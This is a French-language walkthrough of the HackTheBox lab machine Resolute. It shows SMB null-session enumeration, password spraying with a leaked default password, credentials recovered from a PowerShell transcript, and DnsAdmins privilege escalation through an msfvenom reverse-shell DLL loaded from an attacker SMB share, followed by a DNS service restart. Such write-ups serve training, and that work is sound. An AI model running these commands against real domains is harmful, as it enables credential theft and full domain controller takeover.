Contexte: Resolute est une machine Windows de difficulté facile dotée d'Active Directory. L'authentification anonyme Active Directory est utilisée pour obtenir un mot de passe défini par les administrateurs système pour les nouveaux comptes utilisateurs, bien que ce mot de passe semble avoir été modifié depuis. Une analyse de mots de passe révèle qu'il est toujours utilisé pour un autre compte utilisateur du domaine, ce qui nous donne accès au système via WinRM. Un journal de transcription PowerShell contenant les informations d'identification transmises en ligne de commande a été découvert. Ces informations ont permis d'accéder au compte d'un utilisateur membre du groupe DnsAdmins. Ce groupe a la capacité de spécifier que le service Serveur DNS charge une DLL de plug-in. Après le redémarrage du service DNS, l'exécution de commandes sur le contrôleur de domaine dans le contexte NT_AUTHORITY\SYSTEM a pu être réalisée.

ip:10.129.96.155

### Nmap

```python
Initiating Service scan at 14:33
Scanning 24 services on 10.129.96.155
Completed Service scan at 14:34, 56.10s elapsed (24 services on 1 host)
NSE: Script scanning 10.129.96.155.
Initiating NSE at 14:34
Completed NSE at 14:35, 11.54s elapsed
Initiating NSE at 14:35
Completed NSE at 14:35, 3.46s elapsed
Initiating NSE at 14:35
Completed NSE at 14:35, 0.02s elapsed
Nmap scan report for 10.129.96.155
Host is up (0.12s latency).
Not shown: 65510 closed tcp ports (reset)
PORT      STATE    SERVICE      VERSION
53/tcp    open     domain       Simple DNS Plus
88/tcp    open     kerberos-sec Microsoft Windows Kerberos (server time: 2026-05-15 13:40:59Z)
135/tcp   open     msrpc        Microsoft Windows RPC
139/tcp   open     netbios-ssn  Microsoft Windows netbios-ssn
389/tcp   open     ldap         Microsoft Windows Active Directory LDAP (Domain: megabank.local, Site: Default-First-Site-Name)
445/tcp   open     microsoft-ds Windows Server 2016 Standard 14393 microsoft-ds (workgroup: MEGABANK)
464/tcp   open     kpasswd5?
593/tcp   open     ncacn_http   Microsoft Windows RPC over HTTP 1.0
636/tcp   open     tcpwrapped
3268/tcp  open     ldap         Microsoft Windows Active Directory LDAP (Domain: megabank.local, Site: Default-First-Site-Name)
3269/tcp  open     tcpwrapped
5985/tcp  open     http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open     mc-nmf       .NET Message Framing
19310/tcp filtered unknown
47001/tcp open     http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open     msrpc        Microsoft Windows RPC
49665/tcp open     msrpc        Microsoft Windows RPC
49666/tcp open     msrpc        Microsoft Windows RPC
49668/tcp open     msrpc        Microsoft Windows RPC
49671/tcp open     msrpc        Microsoft Windows RPC
49676/tcp open     ncacn_http   Microsoft Windows RPC over HTTP 1.0
49677/tcp open     msrpc        Microsoft Windows RPC
49686/tcp open     msrpc        Microsoft Windows RPC
49710/tcp open     msrpc        Microsoft Windows RPC
49789/tcp open     msrpc        Microsoft Windows RPC
Service Info: Host: RESOLUTE; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 2h26m58s, deviation: 4h02m30s, median: 6m57s
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required
| smb-os-discovery: 
|   OS: Windows Server 2016 Standard 14393 (Windows Server 2016 Standard 6.3)
|   Computer name: Resolute
|   NetBIOS computer name: RESOLUTE\x00
|   Domain name: megabank.local
|   Forest name: megabank.local
|   FQDN: Resolute.megabank.local
|_  System time: 2026-05-15T06:41:52-07:00
| smb2-time: 
|   date: 2026-05-15T13:41:51
|_  start_date: 2026-05-15T13:34:20
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: required

NSE: Script Post-scanning.
Initiating NSE at 14:35
Completed NSE at 14:35, 0.00s elapsed
Initiating NSE at 14:35
Completed NSE at 14:35, 0.00s elapsed
Initiating NSE at 14:35
Completed NSE at 14:35, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 141.38 seconds
           Raw packets sent: 69402 (3.054MB) | Rcvd: 66560 (2.662MB)

```

Domain: megabank.local

DC: Resolute.megabank.local

workgroup: MEGABANK

- 445: à ce niveau il faut lister les partages anonymes, lister les users avec le compte guest et si un mot de passe est trouvé, il faut faire unPassword Spraying pour voir les comptes qui utilisent encore ce mot de passe 
	- users search
```python
[May 15, 2026 - 14:43:58 (WAT)] exegol-htb_Dlab Roselute # netexec smb $target -u '' -p '' --users 
SMB         10.129.96.155   445    RESOLUTE         [*] Windows Server 2016 Standard 14393 x64 (name:RESOLUTE) (domain:megabank.local) (signing:True) (SMBv1:True) (Null Auth:True)
SMB         10.129.96.155   445    RESOLUTE         [+] megabank.local\: 
SMB         10.129.96.155   445    RESOLUTE         -Username-                    -Last PW Set-       -BadPW- -Description-                   
SMB         10.129.96.155   445    RESOLUTE         Administrator                 2026-05-15 13:47:03 0       Built-in account for administering the computer/domain
SMB         10.129.96.155   445    RESOLUTE         Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.129.96.155   445    RESOLUTE         krbtgt                        2019-09-25 13:29:12 0       Key Distribution Center Service Account
SMB         10.129.96.155   445    RESOLUTE         DefaultAccount                <never>             0       A user account managed by the system.
SMB         10.129.96.155   445    RESOLUTE         ryan                          2026-05-15 13:50:27 0        
SMB         10.129.96.155   445    RESOLUTE         marko                         2019-09-27 13:17:14 0       Account created. Password set to Welcome123!
SMB         10.129.96.155   445    RESOLUTE         sunita                        2019-12-03 21:26:29 0        
SMB         10.129.96.155   445    RESOLUTE         abigail                       2019-12-03 21:27:30 0        
SMB         10.129.96.155   445    RESOLUTE         marcus                        2019-12-03 21:27:59 0        
SMB         10.129.96.155   445    RESOLUTE         sally                         2019-12-03 21:28:29 0        
SMB         10.129.96.155   445    RESOLUTE         fred                          2019-12-03 21:29:01 0        
SMB         10.129.96.155   445    RESOLUTE         angela                        2019-12-03 21:29:43 0        
SMB         10.129.96.155   445    RESOLUTE         felicia                       2019-12-03 21:30:53 0        
SMB         10.129.96.155   445    RESOLUTE         gustavo                       2019-12-03 21:31:42 0        
SMB         10.129.96.155   445    RESOLUTE         ulf                           2019-12-03 21:32:19 0        
SMB         10.129.96.155   445    RESOLUTE         stevie                        2019-12-03 21:33:13 0        
SMB         10.129.96.155   445    RESOLUTE         claire                        2019-12-03 21:33:44 0        
SMB         10.129.96.155   445    RESOLUTE         paulo                         2019-12-03 21:34:46 0        
SMB         10.129.96.155   445    RESOLUTE         steve                         2019-12-03 21:35:25 0        
SMB         10.129.96.155   445    RESOLUTE         annette                       2019-12-03 21:36:55 0        
SMB         10.129.96.155   445    RESOLUTE         annika                        2019-12-03 21:37:23 0        
SMB         10.129.96.155   445    RESOLUTE         per                           2019-12-03 21:38:12 0        
SMB         10.129.96.155   445    RESOLUTE         claude                        2019-12-03 21:39:56 0        
SMB         10.129.96.155   445    RESOLUTE         melanie                       2026-05-15 13:51:28 0        
SMB         10.129.96.155   445    RESOLUTE         zach                          2019-12-04 10:39:27 0        
SMB         10.129.96.155   445    RESOLUTE         simon                         2019-12-04 10:39:58 0        
SMB         10.129.96.155   445    RESOLUTE         naoki                         2019-12-04 10:40:44 0        
SMB         10.129.96.155   445    RESOLUTE         [*] Enumerated 27 local users: MEGABANK

```
    marko:Welcome123!
	- Password scraping pour voir qui utilise encore ce mot de passe
```python
[May 15, 2026 - 14:54:38 (WAT)] exegol-htb_Dlab Roselute # netexec smb $target -u users.txt -p 'Welcome123!' --continue-on-success 
SMB         10.129.96.155   445    RESOLUTE         [*] Windows Server 2016 Standard 14393 x64 (name:RESOLUTE) (domain:megabank.local) (signing:True) (SMBv1:True) (Null Auth:True)
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\Administrator:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\Guest:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\krbtgt:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\DefaultAccount:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\ryan:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\marko:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\sunita:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\abigail:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\marcus:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\sally:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\fred:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\angela:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\felicia:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\gustavo:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\ulf:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\stevie:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\claire:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\paulo:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\steve:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\annette:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\annika:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\per:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\claude:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [+] megabank.local\melanie:Welcome123! 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\zach:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\simon:Welcome123! STATUS_LOGON_FAILURE 
SMB         10.129.96.155   445    RESOLUTE         [-] megabank.local\naoki:Welcome123! STATUS_LOGON_FAILURE 

```
	- Nous avons trouvé melanie:Welcome123! qui utilise encore ce mot de passe
	- utilisons ses identifiant pour accéder aux partages
![](images/image-69.png)
- Ces identifiant nous a permit d’avoir un accès winrm sur la machine

![](images/image-70.png)

- Passons à l’élevation de privilège
	- l’exploration du boodhound ne nous conduit à rien
	- On explore aussi l’authorité de certificat
![](images/image-71.png)
    Aucune authorité de certicat avec laquelle ont peut échnager 
	- Pourcourir tous les dossiers
```python
# Depuis evil-winrm melanie
Get-ChildItem C:\ -Recurse -Force -ErrorAction SilentlyContinue | Where-Object { $_.Name -like "*transcript*" -or $_.DirectoryName -like "*transcript*" } | Select FullName
# Scripts PowerShell
Get-ChildItem C:\ -Recurse -Include *.ps1,*.bat,*.cmd -ErrorAction SilentlyContinue | Select FullName
# Fichiers de config
Get-ChildItem C:\ -Recurse -Include *.xml,*.config,*.ini,*.cfg -ErrorAction SilentlyContinue | Select FullName
```
    Rien trouvé
	- Vérification des processus en cours avec ps mais rien n’y figure
	- variable d’environnement avec cmd.exe /c set   mais rien ne sors
	- lister les fichiers caché depuis la racine de l’user avec ls -force et tree /a /f
![](images/image-72.png)
	- Et voilà on tombe sur notre  journal de transcription PowerShell contenant les informations d'identification transmises en ligne de commande  
	- L”analyse de ce fichier nous donne
![](images/image-73.png)
    ryan:Serv3r4Admin4cc123!
    cet utilisateur est censé être membre du groupe DnsAdmins. Ce groupe a la capacité de spécifier que le service Serveur DNS charge une DLL de plug-in
- on se connecte avec ce user, lister ses droits et tenter une élevation de priviliège avec le groupe DNSAdmin
	- Vérifier que l’user appartient bien au groupe avec la commande  net user ryan /domain
![](images/image-74.png)
	-  nous devons créer une DLL de plugin DNS que nous injecterons dans le processus dns.exe sur un serveur DNS cible (contrôleur de domaine)
		- D’abord créer un payload
```plain text
msfvenom -p windows/x64/shell_reverse_tcp LHOST=tun0 LPORT=443 -f dll > dnsprivsec.dll
```
		- créons un partage temporaire depuis notre machine attaquante
![](images/image-75.png)
		- Il faut maintenant enrégistrer la DLL (Dynamic Link Library) malveillante via une clé de registre ServerLevelPluginDll sur le DC 
		-  mais avant ça, il faut lancer une écoute avec nc -lvnp 443 
Comme le service DNS s'exécute avec les privilèges **SYSTEM** (le niveau le plus haut sur une machine Windows), la DLL malveillante est également exécutée avec ces droits au rédémarrage. Cela permet de prendre le contrôle total du contrôleur de domaine.
```python
dnscmd  /config /serverlevelplugindll \\10.10.15.185\share\dnsprivesc.dll
```
![](images/image-76.png)
		- Verifier que notre requête a abouti et que la valeur du registre`ServerLevelPluginDll ` pointe vers notre DLL malveillante
```python
Get-ItemProperty HKLM:\SYSTEM\CurrentControlSet\Services\DNS\Parameters\ -Name ServerLevelPluginDll
```
![](images/image-77.png)
		- Ensuite rédémarrer le service DNS
```python
sc.exe \\Resolute stop dns
sc.exe \\Resolute start dns
```
![](images/image-78.png)
![](images/image-79.png)
        Et voilà shell obtenue
![](images/image-80.png)
        Ainsi nous avons notre flag
        En résumé: 
On a commencé par énumérer les partages SMB avec l'utilisateur **melanie** (mot de passe `Welcome123`), accédant au SYSVOL sans y trouver de credentials. On a ensuite obtenu un shell WinRM avec melanie, puis découvert dans un transcript PowerShell les credentials de **ryan** (`Serv3r4Admin4cc123!`), membre du groupe **DnsAdmins**. On a exploité ce privilège en générant une DLL malveillante avec `msfvenom`, en la servant via un serveur SMB, en écrivant son chemin dans la clé de registre `ServerLevelPluginDll`, puis en redémarrant le service DNS qui tourne en **SYSTEM** — ce qui devrait déclencher le reverse shell sur notre listener netcat.

